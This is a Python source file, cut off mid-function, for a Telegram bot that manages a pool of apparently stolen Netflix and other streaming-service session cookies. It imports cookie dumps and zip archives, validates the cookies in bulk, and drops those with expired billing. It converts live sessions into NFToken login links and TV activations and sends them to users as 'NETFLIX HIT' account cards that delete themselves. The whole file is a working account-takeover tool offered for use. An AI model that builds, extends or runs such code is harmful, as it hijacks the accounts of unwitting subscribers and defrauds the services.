import base64
from concurrent.futures import ThreadPoolExecutor, as_completed
import hashlib
import html
import io
import json
import os
import re
import signal
import sys
import threading
import time
from datetime import datetime, timedelta, timezone

import requests

from nftoken import (
    MAX_COOKIES,
    activate_tv_with_nftoken,
    build_nftoken_link,
    build_tv_nftoken_link,
    extract_cookie_entries,
    extract_cookie_entries_from_zip,
    fetch_nftoken,
    format_expiry,
    identify_streaming_entries,
    identify_streaming_entries_from_zip,
)

TOKEN_FILE = "bot_token.txt"
POOL_FILE = os.environ.get("POOL_FILE", "cookie_pool.json")
GEMINI_API_KEY = os.environ.get("GEMINI_API_KEY", "").strip()
GEMINI_MODEL = os.environ.get("GEMINI_MODEL", "gemini-2.5-flash-lite").strip()
GEMINI_FALLBACK_MODELS = ("gemini-3.1-flash-lite", "gemini-flash-latest", "gemini-3-flash-preview")
TG_API_ID = os.environ.get("TG_API_ID", "").strip()
TG_API_HASH = os.environ.get("TG_API_HASH", "").strip()
TG_SESSION_STRING = os.environ.get("TG_SESSION_STRING", "").strip()
# Add Telegram numeric user IDs here (e.g. {123456789}) to restrict access, or leave empty to allow all.
ALLOWED_USER_IDS = set()
ADMIN_USER_IDS = {8560543587}


def _is_admin(user_id):
    return user_id in ADMIN_USER_IDS
INLINE_LIMIT = 5
POLL_TIMEOUT = 5
STATUS_TTL_SECONDS = 10
RESULT_TTL_SECONDS = 600
RECHECK_INTERVAL_SECONDS = 24 * 60 * 60
MAX_UPLOAD_BYTES = 10 * 1024 * 1024
# Strict one-time use: generated accounts are wasted/retired from the pool and logged.
CYCLE_USED_COOKIES = False


def get_bot_token():
    env_token = os.environ.get("TG_BOT_TOKEN", "").strip()
    if env_token:
        return env_token

    if os.path.exists(TOKEN_FILE):
        with open(TOKEN_FILE, "r", encoding="utf-8") as file_handle:
            saved = file_handle.read().strip()
        if saved:
            return saved

    if sys.stdin.isatty():
        entered = input("Enter Telegram Bot Token: ").strip()
        if entered:
            with open(TOKEN_FILE, "w", encoding="utf-8") as file_handle:
                file_handle.write(entered + "\n")
            print(f"Saved token to {TOKEN_FILE}.")
            return entered

    raise RuntimeError(f"Set TG_BOT_TOKEN or put your bot token in {TOKEN_FILE}.")


class CookiePool:
    def __init__(self, path=POOL_FILE):
        self.path = path
        self._lock = threading.Lock()
        self._cookies = {}  # netflix_id -> {"added_at": int, "last_checked": int}
        self._used = set()  # sha256 hashes of cookies whose nftoken was already generated
        self._generated = []  # history of generated accounts
        self._recheck_running = False
        self._last_recheck = 0
        self._load()

    @staticmethod
    def _hash_cookie(cid):
        return hashlib.sha256(cid.encode("utf-8")).hexdigest()

    def _load(self):
        if not os.path.exists(self.path):
            return
        try:
            with open(self.path, "r", encoding="utf-8") as fh:
                data = json.load(fh)
            if isinstance(data, dict) and isinstance(data.get("cookies"), dict):
                self._cookies = data["cookies"]
                self._last_recheck = int(data.get("last_recheck", 0))
                used = data.get("used", [])
                if isinstance(used, list):
                    self._used = set(used)
                gen = data.get("generated", [])
                if isinstance(gen, list):
                    self._generated = gen
        except Exception:
            self._cookies = {}
            self._used = set()
            self._generated = []

    def _save_locked(self):
        tmp_path = f"{self.path}.tmp"
        payload = {
            "last_recheck": self._last_recheck,
            "cookies": self._cookies,
            "used": list(self._used),
            "generated": self._generated[-500:],
        }
        with open(tmp_path, "w", encoding="utf-8") as fh:
            json.dump(payload, fh)
        os.replace(tmp_path, self.path)

    def _record_generated_locked(self, svc, cid, info, url=""):
        label = (info or {}).get("Email") or (info or {}).get("Name") or (cid[:24] + "..." if len(cid) > 24 else cid)
        self._generated.append({
            "service": svc,
            "account": str(label),
            "plan": str((info or {}).get("Plan") or (info or {}).get("Quality") or ""),
            "country": str((info or {}).get("Country") or ""),
            "url": url,
            "generated_at": int(time.time()),
        })

    def get_generated(self, limit=20):
        with self._lock:
            return len(self._generated), list(reversed(self._generated[-limit:]))

    def count(self):
        with self._lock:
            return len(self._cookies)

    def last_recheck(self):
        with self._lock:
            return self._last_recheck

    @staticmethod
    def _normalize_entry(item):
        if isinstance(item, dict):
            svc = item.get("service") or "Netflix"
            cid = item.get("cookie", "")
            cookies_map = dict(item.get("cookies") or ({cid: cid} if cid else {}))
            info = dict(item.get("info") or {})
            url = item.get("url") or "https://www.netflix.com"
            source = item.get("source") or "Direct Paste"
            return svc, cid, cookies_map, info, url, source
        return "Netflix", str(item), {"NetflixId": str(item)}, {}, "https://www.netflix.com", "Direct Paste"

    @staticmethod
    def _storage_key(svc, cid):
        return cid if svc == "Netflix" else f"{svc}::{cid}"

    def service_counts(self):
        counts = {}
        with self._lock:
            for data in self._cookies.values():
                svc = data.get("service") or "Netflix"
                counts[svc] = counts.get(svc, 0) + 1
        return counts

    def file_counts(self):
        counts = {}
        with self._lock:
            for data in self._cookies.values():
                src = data.get("source") or "Unknown Source"
                counts[src] = counts.get(src, 0) + 1
        return sorted(counts.items(), key=lambda x: (-x[1], x[0]))

    def add_many(self, cookies):
        now = int(time.time())
        added = 0
        skipped = 0
        with self._lock:
            for item in cookies:
                svc, cid, cookies_map, info, url, source = self._normalize_entry(item)
                skey = self._storage_key(svc, cid)
                is_used = (not CYCLE_USED_COOKIES) and (self._hash_cookie(skey) in self._used)
                if not cid or skey in self._cookies or is_used:
                    skipped += 1
                else:
                    self._cookies[skey] = {
                        "service": svc,
                        "cookie": cid,
                        "cookies": cookies_map,
                        "url": url,
                        "source": source,
                        "added_at": now,
                        "last_checked": 0,
                        "info": info,
                    }
                    added += 1
            if added:
                self._save_locked()
            total = len(self._cookies)
        return added, skipped, total

    def add_validated(self, cookies):
        now = int(time.time())
        candidates = []
        skipped = 0

        with self._lock:
            seen_batch = set()
            for item in cookies:
                svc, cid, cookies_map, info, url, source = self._normalize_entry(item)
                skey = self._storage_key(svc, cid)
                is_used = (not CYCLE_USED_COOKIES) and (self._hash_cookie(skey) in self._used)
                if not cid or skey in seen_batch or skey in self._cookies or is_used:
                    skipped += 1
                    continue
                seen_batch.add(skey)
                candidates.append((skey, svc, cid, cookies_map, info, url, source))

        added = 0
        wasted = 0
        net_err = 0

        nf_candidates = []
        for skey, svc, cid, cookies_map, info, url, source in candidates:
            if svc != "Netflix":
                with self._lock:
                    is_used = (not CYCLE_USED_COOKIES) and (self._hash_cookie(skey) in self._used)
                    if skey not in self._cookies and not is_used:
                        self._cookies[skey] = {
                            "service": svc,
                            "cookie": cid,
                            "cookies": cookies_map,
                            "url": url,
                            "source": source,
                            "added_at": now,
                            "last_checked": now,
                            "info": info,
                        }
                        added += 1
                continue

            if _is_billing_expired(info):
                wasted += 1
                continue
            nf_candidates.append((skey, cid, cookies_map, info, url, source))

        if nf_candidates:
            def _check_one(item):
                skey, cid, cookies_map, info, url, source = item
                try:
                    fetch_nftoken(cid)
                    return ("ok", skey, cid, cookies_map, info, url, source)
                except ValueError:
                    return ("wasted", skey, cid, cookies_map, info, url, source)
                except requests.RequestException:
                    return ("err", skey, cid, cookies_map, info, url, source)

            with ThreadPoolExecutor(max_workers=15) as executor:
                futures = [executor.submit(_check_one, item) for item in nf_candidates]
                for fut in as_completed(futures):
                    status, skey, cid, cookies_map, info, url, source = fut.result()
                    if status == "ok":
                        with self._lock:
                            is_used = (not CYCLE_USED_COOKIES) and (self._hash_cookie(skey) in self._used)
                            if skey not in self._cookies and not is_used:
                                self._cookies[skey] = {
                                    "service": "Netflix",
                                    "cookie": cid,
                                    "cookies": cookies_map,
                                    "url": url,
                                    "source": source,
                                    "added_at": now,
                                    "last_checked": now,
                                    "info": info,
                                }
                                added += 1
                    elif status == "wasted":
                        wasted += 1
                    else:
                        net_err += 1

        with self._lock:
            if added:
                self._save_locked()
            total = len(self._cookies)

        return added, wasted, skipped, net_err, total

    def clear_service(self, service_name):
        target = service_name.strip().lower()
        removed = 0
        with self._lock:
            if target == "all":
                removed = len(self._cookies)
                self._cookies.clear()
            else:
                keys_to_remove = [
                    k for k, v in self._cookies.items()
                    if (v.get("service") or "Netflix").lower() == target
                ]
                for k in keys_to_remove:
                    self._cookies.pop(k, None)
                    removed += 1
            if removed:
                self._save_locked()
            total = len(self._cookies)
        return removed, total

    def reclassify_service(self, source_service, target_service):
        src_lower = source_service.strip().lower()
        tgt_clean = target_service.strip()
        moved = 0
        with self._lock:
            keys_to_move = [
                k for k, v in self._cookies.items()
                if (v.get("service") or "Netflix").lower() == src_lower
            ]
            for old_key in keys_to_move:
                entry = self._cookies.pop(old_key)
                cid = entry.get("cookie") or old_key
                entry["service"] = tgt_clean
                new_key = self._storage_key(tgt_clean, cid)
                self._cookies[new_key] = entry
                moved += 1
            if moved:
                self._save_locked()
            total = len(self._cookies)
        return moved, total

    def pop_valid_cookie(self):
        with requests.Session() as session:
            with self._lock:
                max_checks = len(self._cookies)
            checked = 0
            while checked < max_checks:
                with self._lock:
                    if not self._cookies:
                        return None
                    cid = next(iter(self._cookies))
                    entry_data = self._cookies.pop(cid)
                    self._save_locked()

                checked += 1
                info = entry_data.get("info") or {}
                if _is_billing_expired(info):
                    continue
                if _is_billing_expired(info):
                    wasted += 1
                    continue

                try:
                    token, expires = fetch_nftoken(cid, session=session)
                    link = build_nftoken_link(token)
                    with self._lock:
                        if CYCLE_USED_COOKIES:
                            self._cookies[cid] = entry_data
                        else:
                            self._used.add(self._hash_cookie(cid))
                        self._record_generated_locked("Netflix", cid, info, url=link)
                        self._save_locked()
                    return cid, token, expires, info
                except ValueError:
                    continue
                except requests.RequestException:
                    with self._lock:
                        self._cookies[cid] = entry_data
                        self._save_locked()
                    return None

    @staticmethod
    def _matches_filters(entry_data, filters):
        if not filters:
            return True
        info = entry_data.get("info") or {}
        svc = (entry_data.get("service") or "Netflix").lower()
        info_lower = {str(k).lower(): str(v).lower() for k, v in info.items()}
        info_lower["service"] = svc
        info_lower["source"] = (entry_data.get("source") or "").lower()
        for fk, fv in filters.items():
            if not fv:
                continue
            target = str(fv).lower()
            fk_lower = str(fk).lower()
            if fk_lower in info_lower:
                if target not in info_lower[fk_lower]:
                    return False
            else:
                if not any(target in val for val in info_lower.values()):
                    return False
        return True

    def count_matching(self, filters=None):
        with self._lock:
            if not filters:
                return len(self._cookies)
            return sum(
                1 for data in self._cookies.values() if self._matches_filters(data, filters)
            )

    def pop_valid(self, count=1, filters=None):
        results = []
        wasted = 0
        with requests.Session() as session:
            with self._lock:
                max_checks = len(self._cookies)
            checked = 0
            while len(results) < count and checked < max_checks:
                with self._lock:
                    if not self._cookies:
                        break
                    skey = None
                    for candidate_key, candidate_data in self._cookies.items():
                        if self._matches_filters(candidate_data, filters):
                            skey = candidate_key
                            break
                    if skey is None:
                        break
                    entry_data = self._cookies.pop(skey)
                    self._save_locked()

                checked += 1
                svc = entry_data.get("service") or "Netflix"
                cid = entry_data.get("cookie") or skey
                cookies_map = entry_data.get("cookies") or {"NetflixId": cid}
                info = entry_data.get("info") or {}
                svc_url = entry_data.get("url") or "https://www.netflix.com"
                src = entry_data.get("source") or "Direct Paste"

                if svc != "Netflix":
                    with self._lock:
                        if CYCLE_USED_COOKIES:
                            self._cookies[skey] = entry_data
                        else:
                            self._used.add(self._hash_cookie(skey))
                        self._record_generated_locked(svc, cid, info, url=svc_url)
                        self._save_locked()
                    results.append((svc_url, None, info, svc, cookies_map, src))
                    continue

                if _is_billing_expired(info):
                    wasted += 1
                    continue

                try:
                    token, expires = fetch_nftoken(cid, session=session)
                    link = build_nftoken_link(token)
                    with self._lock:
                        if CYCLE_USED_COOKIES:
                            self._cookies[skey] = entry_data
                        else:
                            self._used.add(self._hash_cookie(skey))
                        self._record_generated_locked("Netflix", cid, info, url=link)
                        self._save_locked()
                    results.append((link, expires, info, "Netflix", cookies_map, src))
                except ValueError:
                    wasted += 1
                except requests.RequestException:
                    with self._lock:
                        self._cookies[skey] = entry_data
                        self._save_locked()
                    break

        return results, wasted, self.count()

    def recheck_all(self):
        with self._lock:
            if self._recheck_running:
                return None
            self._recheck_running = True
            snapshot = list(self._cookies.keys())

        valid = 0
        wasted = 0
        errors = 0
        now = int(time.time())

        try:
            with requests.Session() as session:
                for skey in snapshot:
                    with self._lock:
                        entry = self._cookies.get(skey)
                    if not entry:
                        continue
                    svc = entry.get("service") or "Netflix"
                    cid = entry.get("cookie") or skey
                    if svc != "Netflix":
                        with self._lock:
                            if skey in self._cookies:
                                self._cookies[skey]["last_checked"] = now
                        valid += 1
                        continue
                    if _is_billing_expired(entry.get("info")):
                        with self._lock:
                            self._cookies.pop(skey, None)
                        wasted += 1
                        continue
                    try:
                        fetch_nftoken(cid, session=session)
                        with self._lock:
                            if skey in self._cookies:
                                self._cookies[skey]["last_checked"] = now
                        valid += 1
                    except ValueError:
                        with self._lock:
                            self._cookies.pop(skey, None)
                        wasted += 1
                    except requests.RequestException:
                        errors += 1

            with self._lock:
                self._last_recheck = now
                self._save_locked()
                remaining = len(self._cookies)
        finally:
            with self._lock:
                self._recheck_running = False

        return valid, wasted, errors, remaining


class TelegramBot:
    def __init__(self, token):
        self.base_url = f"https://api.telegram.org/bot{token}"
        self.file_url = f"https://api.telegram.org/file/bot{token}"
        self.tg = requests.Session()
        self.poll_session = requests.Session()
        self._lock = threading.Lock()

    def call(self, method, data=None, json_payload=None, files=None, timeout=35, retries=3, use_poll_session=False):
        last_exc = None
        for attempt in range(retries):
            try:
                if use_poll_session:
                    resp = self.poll_session.post(
                        f"{self.base_url}/{method}",
                        data=data,
                        json=json_payload,
                        files=files,
                        timeout=timeout,
                    )
                else:
                    with self._lock:
                        resp = self.tg.post(
                            f"{self.base_url}/{method}",
                            data=data,
                            json=json_payload,
                            files=files,
                            timeout=timeout,
                        )
                if resp.status_code in (429, 500, 502, 503, 504) and attempt < retries - 1:
                    time.sleep(1.5 * (attempt + 1))
                    continue
                resp.raise_for_status()
                payload = resp.json()
                if not payload.get("ok"):
                    raise RuntimeError(payload.get("description", f"Telegram API error on {method}"))
                return payload["result"]
            except (requests.ConnectionError, requests.Timeout) as exc:
                last_exc = exc
                if attempt < retries - 1:
                    time.sleep(1.5 * (attempt + 1))
                    continue
                raise
            except requests.HTTPError as exc:
                last_exc = exc
                raise
        raise last_exc

    def send_message(self, chat_id, text, reply_to=None, reply_markup=None, parse_mode=None):
        data = {"chat_id": chat_id, "text": text, "disable_web_page_preview": True}
        if reply_to:
            data["reply_to_message_id"] = reply_to
        if reply_markup:
            data["reply_markup"] = json.dumps(reply_markup)
        if parse_mode:
            data["parse_mode"] = parse_mode
        return self.call("sendMessage", data=data)

    def send_rich_message(self, chat_id, rich_html, reply_markup=None):
        payload = {
            "chat_id": chat_id,
            "rich_message": {
                "html": rich_html,
                "is_rtl": False,
                "skip_entity_detection": False,
            },
        }
        if reply_markup:
            payload["reply_markup"] = reply_markup
        return self.call("sendRichMessage", json_payload=payload)

    def answer_callback(self, callback_id, text=None):
        data = {"callback_query_id": callback_id}
        if text:
            data["text"] = text
        try:
            self.call("answerCallbackQuery", data=data, timeout=15)
        except Exception:
            pass

    def edit_message(self, chat_id, message_id, text):
        try:
            self.call(
                "editMessageText",
                data={
                    "chat_id": chat_id,
                    "message_id": message_id,
                    "text": text,
                    "disable_web_page_preview": True,
                },
            )
        except Exception:
            pass

    def delete_message(self, chat_id, message_id):
        try:
            self.call("deleteMessage", data={"chat_id": chat_id, "message_id": message_id}, timeout=15)
        except Exception:
            pass

    def schedule_delete(self, chat_id, message_id, delay_seconds):
        timer = threading.Timer(delay_seconds, self.delete_message, args=(chat_id, message_id))
        timer.daemon = True
        timer.start()

    def send_document(self, chat_id, filename, content_bytes, caption=None, reply_to=None):
        data = {"chat_id": chat_id}
        if caption:
            data["caption"] = caption
        if reply_to:
            data["reply_to_message_id"] = reply_to
        files = {"document": (filename, io.BytesIO(content_bytes), "text/plain")}
        return self.call("sendDocument", data=data, files=files, timeout=60)

    def send_photo(self, chat_id, photo_bytes, caption=None, reply_markup=None, parse_mode=None):
        data = {"chat_id": chat_id}
        if caption:
            data["caption"] = caption
        if reply_markup:
            data["reply_markup"] = json.dumps(reply_markup)
        if parse_mode:
            data["parse_mode"] = parse_mode
        files = {"photo": ("account.png", io.BytesIO(photo_bytes), "image/png")}
        return self.call("sendPhoto", data=data, files=files, timeout=60)

    def download_file_bytes(self, file_id):
        info = self.call("getFile", data={"file_id": file_id})
        file_path = info["file_path"]
        resp = self.tg.get(f"{self.file_url}/{file_path}", timeout=60)
        resp.raise_for_status()
        return resp.content


def process_cookies(entries):
    results = []
    failed = 0
    with requests.Session() as session:
        for item in entries:
            cid = item["cookie"] if isinstance(item, dict) else item
            info = (item.get("info") or {}) if isinstance(item, dict) else {}
            try:
                token, expires = fetch_nftoken(cid, session=session)
                results.append((build_nftoken_link(token), expires, info))
            except (requests.RequestException, ValueError):
                failed += 1
    return results, failed


COUNTRY_TIMEZONES = {
    "AE": ("Asia/Dubai", "GST", 4.0),
    "AR": ("America/Argentina/Buenos_Aires", "ART", -3.0),
    "AT": ("Europe/Vienna", "CET", 1.0),
    "AU": ("Australia/Sydney", "AEST", 10.0),
    "BD": ("Asia/Dhaka", "BST", 6.0),
    "BE": ("Europe/Brussels", "CET", 1.0),
    "BR": ("America/Sao_Paulo", "BRT", -3.0),
    "CA": ("America/Toronto", "EST", -5.0),
    "CH": ("Europe/Zurich", "CET", 1.0),
    "CL": ("America/Santiago", "CLT", -4.0),
    "CO": ("America/Bogota", "COT", -5.0),
    "DE": ("Europe/Berlin", "CET", 1.0),
    "DK": ("Europe/Copenhagen", "CET", 1.0),
    "EG": ("Africa/Cairo", "EET", 2.0),
    "ES": ("Europe/Madrid", "CET", 1.0),
    "FI": ("Europe/Helsinki", "EET", 2.0),
    "FR": ("Europe/Paris", "CET", 1.0),
    "GB": ("Europe/London", "GMT", 0.0),
    "HK": ("Asia/Hong_Kong", "HKT", 8.0),
    "ID": ("Asia/Jakarta", "WIB", 7.0),
    "IE": ("Europe/Dublin", "GMT", 0.0),
    "IN": ("Asia/Kolkata", "IST", 5.5),
    "IT": ("Europe/Rome", "CET", 1.0),
    "JP": ("Asia/Tokyo", "JST", 9.0),
    "KR": ("Asia/Seoul", "KST", 9.0),
    "MX": ("America/Mexico_City", "CST", -6.0),
    "MY": ("Asia/Kuala_Lumpur", "MYT", 8.0),
    "NG": ("Africa/Lagos", "WAT", 1.0),
    "NL": ("Europe/Amsterdam", "CET", 1.0),
    "NO": ("Europe/Oslo", "CET", 1.0),
    "NZ": ("Pacific/Auckland", "NZST", 12.0),
    "PE": ("America/Lima", "PET", -5.0),
    "PH": ("Asia/Manila", "PHT", 8.0),
    "PL": ("Europe/Warsaw", "CET", 1.0),
    "PT": ("Europe/Lisbon", "WET", 0.0),
    "RO": ("Europe/Bucharest", "EET", 2.0),
    "RU": ("Europe/Moscow", "MSK", 3.0),
    "SA": ("Asia/Riyadh", "AST", 3.0),
    "SE": ("Europe/Stockholm", "CET", 1.0),
    "SG": ("Asia/Singapore", "SGT", 8.0),
    "TH": ("Asia/Bangkok", "ICT", 7.0),
    "TR": ("Europe/Istanbul", "TRT", 3.0),
    "TW": ("Asia/Taipei", "CST", 8.0),
    "UA": ("Europe/Kyiv", "EET", 2.0),
    "UK": ("Europe/London", "GMT", 0.0),
    "US": ("America/New_York", "EST", -5.0),
    "VN": ("Asia/Ho_Chi_Minh", "ICT", 7.0),
    "ZA": ("Africa/Johannesburg", "SAST", 2.0),
}


def _resolve_country_tz(info):
    country_raw = (info or {}).get("Country") or (info or {}).get("Region") or ""
    match = re.match(r"^\s*([A-Za-z]{2})\b", str(country_raw))
    if not match:
        return timezone.utc, "UTC"

    code = match.group(1).upper()
    entry = COUNTRY_TIMEZONES.get(code)
    if not entry:
        return timezone.utc, "UTC"

    iana_name, abbr, offset_hours = entry
    try:
        from zoneinfo import ZoneInfo

        tz = ZoneInfo(iana_name)
        now_abbr = datetime.now(tz).tzname() or abbr
        return tz, now_abbr
    except Exception:
        return timezone(timedelta(hours=offset_hours)), abbr


def _parse_billing_date(raw_val):
    val = str(raw_val or "").strip()
    if not val or val.lower() in ("none", "n/a", "unknown", "na", "-"):
        return None
    # Strip trailing time/timezone text if ISO date starts the string.
    iso_head = re.match(r"^(\d{4}[-/]\d{1,2}[-/]\d{1,2})\b", val)
    if iso_head:
        val_try = iso_head.group(1).replace("/", "-")
        try:
            return datetime.strptime(val_try, "%Y-%m-%d").date()
        except ValueError:
            pass
    for fmt in (
        "%Y-%m-%d",
        "%Y/%m/%d",
        "%d-%m-%Y",
        "%d/%m/%Y",
        "%d.%m.%Y",
        "%b %d, %Y",
        "%B %d, %Y",
        "%d %b %Y",
        "%d %B %Y",
    ):
        try:
            return datetime.strptime(val, fmt).date()
        except ValueError:
            continue
    return None


def _is_billing_expired(info):
    if not info:
        return False
    raw = (
        info.get("Next Billing")
        or info.get("Next Payment")
        or info.get("Billing")
        or ""
    )
    billing_date = _parse_billing_date(raw)
    if billing_date is None:
        return False
    tz, _ = _resolve_country_tz(info)
    today = datetime.now(tz).date()
    return billing_date <= today


def _format_expiry_for_country(expires, info=None):
    if not isinstance(expires, (int, float)):
        return "UTC", "Unknown"
    tz, tz_label = _resolve_country_tz(info)
    dt = datetime.fromtimestamp(expires, tz=tz)
    rem = max(0, int(expires - time.time()))
    hrs, rem = divmod(rem, 3600)
    mins, secs = divmod(rem, 60)
    return tz_label, f"{dt.strftime('%Y-%m-%d %H:%M:%S')} {tz_label} (Remaining: {hrs}h {mins:02d}m {secs:02d}s)"


def format_results_text(results):
    blocks = []
    for item in results:
        url, expires = item[0], item[1]
        info = item[2] if len(item) > 2 else {}
        lines = [f"Login URL : {url}", f"Expires   : {format_expiry(expires)}"]
        if info:
            lines.append("Account   :")
            for k, v in info.items():
                lines.append(f"  - {k}: {v}")
        blocks.append("\n".join(lines))
    return "\n\n".join(blocks)


def _load_ui_fonts():
    from PIL import ImageFont

    for regular, bold in (
        ("C:\\Windows\\Fonts\\segoeui.ttf", "C:\\Windows\\Fonts\\segoeuib.ttf"),
        ("C:\\Windows\\Fonts\\arial.ttf", "C:\\Windows\\Fonts\\arialbd.ttf"),
    ):
        if os.path.exists(regular) and os.path.exists(bold):
            return ImageFont.truetype(regular, 18), ImageFont.truetype(bold, 18)
    default = ImageFont.load_default()
    return default, default


def _wrap_text_lines(draw, text, font, max_width):
    lines = []
    for para in str(text).splitlines() or [""]:
        words = para.split(" ")
        current = ""
        for word in words:
            candidate = f"{current} {word}".strip()
            if draw.textlength(candidate, font=font) <= max_width:
                current = candidate
            else:
                if current:
                    lines.append(current)
                current = word
        if current or not para:
            lines.append(current)
    return lines or [""]


def render_account_table_png(expires, info):
    from PIL import Image, ImageDraw

    font_reg, font_bold = _load_ui_fonts()
    col1_w = 240
    col2_w = 420
    pad_x = 16
    pad_y = 10
    line_h = 24
    total_w = col1_w + col2_w

    rows = list(info.items()) if info else []
    rows.append(("Valid Till (UTC)", _format_utc_and_remaining(expires)))

    dummy = Image.new("RGB", (total_w, 100), "white")
    d_draw = ImageDraw.Draw(dummy)

    wrapped_rows = []
    total_h = 44 + 42  # header + hit banner
    for k, v in rows:
        k_lines = _wrap_text_lines(d_draw, k, font_reg, col1_w - 2 * pad_x)
        v_lines = _wrap_text_lines(d_draw, v, font_reg, col2_w - 2 * pad_x)
        n_lines = max(len(k_lines), len(v_lines))
        row_h = n_lines * line_h + 2 * pad_y
        wrapped_rows.append((k_lines, v_lines, row_h))
        total_h += row_h

    img = Image.new("RGB", (total_w + 1, total_h + 1), "#FFFFFF")
    draw = ImageDraw.Draw(img)

    border = "#D1D5DB"
    header_bg = "#F3F4F6"
    blue_fg = "#2B7A9E"
    dark_fg = "#111827"
    green_fg = "#15803D"

    # Header row
    draw.rectangle([0, 0, total_w, 44], fill=header_bg, outline=border)
    draw.line([col1_w, 0, col1_w, 44], fill=border)
    draw.text((col1_w // 2, 22), "INFO", fill=dark_fg, font=font_bold, anchor="mm")
    draw.text((col1_w + col2_w // 2, 22), "DETAILS", fill=dark_fg, font=font_bold, anchor="mm")

    # Hit row
    y = 44
    draw.rectangle([0, y, total_w, y + 42], fill="#FFFFFF", outline=border)
    draw.text((pad_x, y + 21), "NETFLIX HIT", fill=green_fg, font=font_bold, anchor="lm")
    y += 42

    for k_lines, v_lines, row_h in wrapped_rows:
        draw.rectangle([0, y, total_w, y + row_h], fill="#FFFFFF", outline=border)
        draw.line([col1_w, y, col1_w, y + row_h], fill=border)
        for i, line in enumerate(k_lines):
            draw.text((pad_x, y + pad_y + i * line_h), line, fill=blue_fg, font=font_reg)
        for i, line in enumerate(v_lines):
            draw.text((col1_w + pad_x, y + pad_y + i * line_h), line, fill=dark_fg, font=font_reg)
        y += row_h

    buf = io.BytesIO()
    img.save(buf, format="PNG")
    return buf.getvalue()


def format_account_card_caption():
    return (
        "<b>🎉 HERE IS YOUR NETFLIX ACCOUNT!</b>\n"
        "<blockquote>CLICK THE BUTTONS BELOW TO GET YOUR LOGIN LINKS.\n"
        "⚠️ This message auto-deletes in 10 minutes.</blockquote>"
    )


def _e(v):
    return html.escape(str(v)).replace("\n", "<br/>")


def _build_html_table(title, subtitle, rows, footer, copy_block=None):
    body_rows = "".join(
        f'<tr><td align="left">{_e(k)}</td><td align="left">{_e(v)}</td></tr>'
        for k, v in rows
    )
    copy_row = (
        f'<tr><td align="left">Copy</td><td align="left"><code>{_e(copy_block[:2500])}</code></td></tr>'
        if copy_block
        else ""
    )
    footer_html = (
        f"<blockquote><code>{_e(footer)}</code></blockquote>"
        if footer
        else ""
    )
    return (
        f"<p>🎉 <b>{_e(title.lstrip('🎉🤖📦 ').strip())}</b></p>"
        "<table bordered striped>"
        '<tr><th align="center">INFO</th><th align="center">DETAILS</th></tr>'
        f'<tr><td colspan="2" align="left"><code>{_e(subtitle)}</code></td></tr>'
        + body_rows
        + copy_row
        + "</table>"
        + footer_html
    )


def _build_pipe_table(title, subtitle, rows, footer, copy_block=None):
    lines = [
        f"<b>{html.escape(title)}</b>",
        "",
        "<b>ɪɴғᴏ | ᴅᴇᴛᴀɪʟs</b>",
        f"<b>{html.escape(subtitle)}</b>",
    ]
    for k, v in rows:
        lines.append(f"<code>{html.escape(str(k))}</code> | {html.escape(str(v))}")
    if copy_block:
        lines.append("")
        lines.append(f"<pre>{html.escape(copy_block[:3000])}</pre>")
    if footer:
        lines.append("")
        lines.append(f"<blockquote>{html.escape(footer)}</blockquote>")
    return "\n".join(lines)


def _send_rich_table(bot, chat_id, title, subtitle, rows, footer, reply_markup=None, ttl=STATUS_TTL_SECONDS, copy_block=None):
    rich_html = _build_html_table(title, subtitle, rows, footer, copy_block=copy_block)
    try:
        msg = bot.send_rich_message(chat_id, rich_html, reply_markup=reply_markup)
    except Exception:
        msg = bot.send_message(
            chat_id,
            _build_pipe_table(title, subtitle, rows, footer, copy_block=copy_block),
            reply_markup=reply_markup,
            parse_mode="HTML",
        )
    if ttl and isinstance(msg, dict) and msg.get("message_id"):
        bot.schedule_delete(chat_id, msg["message_id"], ttl)
    return msg


def format_account_card_table_html(expires, info):
    rows = list(info.items()) if info else []
    tz_label, valid_text = _format_expiry_for_country(expires, info)
    rows.append((f"Valid Till ({tz_label})", valid_text))
    return _build_html_table(
        "🎉 ʜᴇʀᴇ ɪs ʏᴏᴜʀ ɴᴇᴛғʟɪx ᴀᴄᴄᴏᴜɴᴛ!",
        "✅ ɴᴇᴛғʟɪx ʜɪᴛ",
        rows,
        "ᴄʟɪᴄᴋ ᴛʜᴇ ʙᴜᴛᴛᴏɴs ʙᴇʟᴏᴡ ᴛᴏ ɢᴇᴛ ʏᴏᴜʀ ʟᴏɢɪɴ ʟɪɴᴋs.\n⚠️ Auto-deletes in 10 minutes.",
    )


def format_account_card_html(url, expires, info):
    rows = list(info.items()) if info else []
    tz_label, valid_text = _format_expiry_for_country(expires, info)
    rows.append((f"Valid Till ({tz_label})", valid_text))
    return _build_pipe_table(
        "🎉 ʜᴇʀᴇ ɪs ʏᴏᴜʀ ɴᴇᴛғʟɪx ᴀᴄᴄᴏᴜɴᴛ!",
        "✅ ɴᴇᴛғʟɪx ʜɪᴛ",
        rows,
        "ᴄʟɪᴄᴋ ᴛʜᴇ ʙᴜᴛᴛᴏɴs ʙᴇʟᴏᴡ ᴛᴏ ɢᴇᴛ ʏᴏᴜʀ ʟᴏɢɪɴ ʟɪɴᴋs.\n⚠️ Auto-deletes in 10 minutes.",
    )


def _login_keyboard(url):
    return {
        "inline_keyboard": [
            [
                {"text": "📱 PHONE LOGIN", "url": url},
                {"text": "🖥 PC LOGIN", "url": url},
            ],
            [
                {"text": "📺 Paste 6-Digit TV Code", "callback_data": "tv_prompt"},
                {"text": "Generate Another", "callback_data": "generate:1"},
            ],
            [
                {"text": "Pool Status", "callback_data": "pool"},
            ],
        ]
    }


REFILL_CHATS = set()
LAST_RESULT_MSGS = {}  # chat_id -> [message_id, ...]
LAST_MENU_MSG = {}     # chat_id -> message_id


def _clear_last_results(bot, chat_id):
    for mid in LAST_RESULT_MSGS.pop(chat_id, []):
        bot.delete_message(chat_id, mid)


def _record_result_msg(chat_id, msg):
    if isinstance(msg, dict) and msg.get("message_id"):
        LAST_RESULT_MSGS.setdefault(chat_id, []).append(msg["message_id"])


def _menu_keyboard(chat_id, pool=None, is_admin=True):
    refill_label = "Refill Mode: ON" if chat_id in REFILL_CHATS else "Refill Mode: OFF"
    rows = []
    if pool is not None:
        counts = sorted(pool.service_counts().items(), key=lambda x: (-x[1], x[0]))
        pair = []
        for svc, cnt in counts[:8]:
            pair.append({"text": f"{svc} ({cnt})", "callback_data": f"generate:1:{svc}"})
            if len(pair) == 2:
                rows.append(pair)
                pair = []
        if pair:
            rows.append(pair)
    if not rows:
        rows.append([{"text": "Generate", "callback_data": "generate:1"}])
    rows.append([
